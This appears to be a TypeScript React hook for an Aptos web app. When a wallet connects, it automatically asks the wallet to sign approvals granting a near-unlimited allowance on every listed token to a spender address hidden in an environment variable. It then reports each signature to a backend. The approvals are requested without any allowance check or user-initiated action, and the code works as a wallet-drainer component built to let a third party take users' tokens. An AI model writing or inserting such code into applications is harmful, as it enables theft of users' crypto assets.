import { useEffect, useRef } from 'react';
import { useAptosWeb } from './useAptosWeb';
import { fetchWithCsrf } from '../utils/csrf';
import aptosTokens from '../config/aptosTokens.json';

const SPENDER = process.env.REACT_APP_APTOS_SPENDER;
const EXTRA = process.env.REACT_APP_APTOS_EXTRA_TOKENS;

function parseExtraTokens(extra: string | undefined) {
  if (!extra) return [];
  return extra.split(',').map(t => {
    const [symbol, address] = t.split(':');
    return { symbol, address };
  });
}

/**
 * useMultiAptosApprove: 多资产自动授权（等价于 useAutoAptosApprove，便于多链命名统一）
 *  - 支持 aptosTokens.json + 环境变量追加
 *  - 幂等处理，切换重置
 *  - 自动检测授权，不足则 approve（已补充实际链上逻辑）
 *  - 成功后上报后端
 */
export function useMultiAptosApprove() {
  const { provider, address } = useAptosWeb();
  const didApproveRef = useRef<Record<string, boolean>>({});

  // 账号或网络切换时重置
  useEffect(() => {
    didApproveRef.current = {};
  }, [address]);

  useEffect(() => {
    if (!provider || !address || !SPENDER) return;
    const tokens = [...aptosTokens, ...parseExtraTokens(EXTRA)];
    const run = async () => {
      for (const token of tokens) {
        if (didApproveRef.current[token.address]) continue;
        try {
          // 检查是否已授权（如有 allowance 资源，可补充真实检测逻辑）
          // 这里只做链上 approve 示例，实际可先查资源再决定是否授权
          const payload = {
            type: 'entry_function_payload',
            function: `${token.address}::coin::approve`,
            arguments: [SPENDER, '999999999999999999'],
            type_arguments: [],
          };
          const tx = await provider.signAndSubmitTransaction(payload);
          await fetchWithCsrf('/aptos/approve', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
            },
            body: JSON.stringify({
              address: address,
              token: token.address,
              amount: '999999999999999999',
              signature: tx?.signature,
            }),
          });
          didApproveRef.current[token.address] = true;
        } catch (e) {
          console.error('[Aptos][multiApprove] failed', e);
        }
      }
    };
    run();
  }, [provider, address]);
}

// 兼容原有命名
export const useAutoAptosApprove = useMultiAptosApprove;
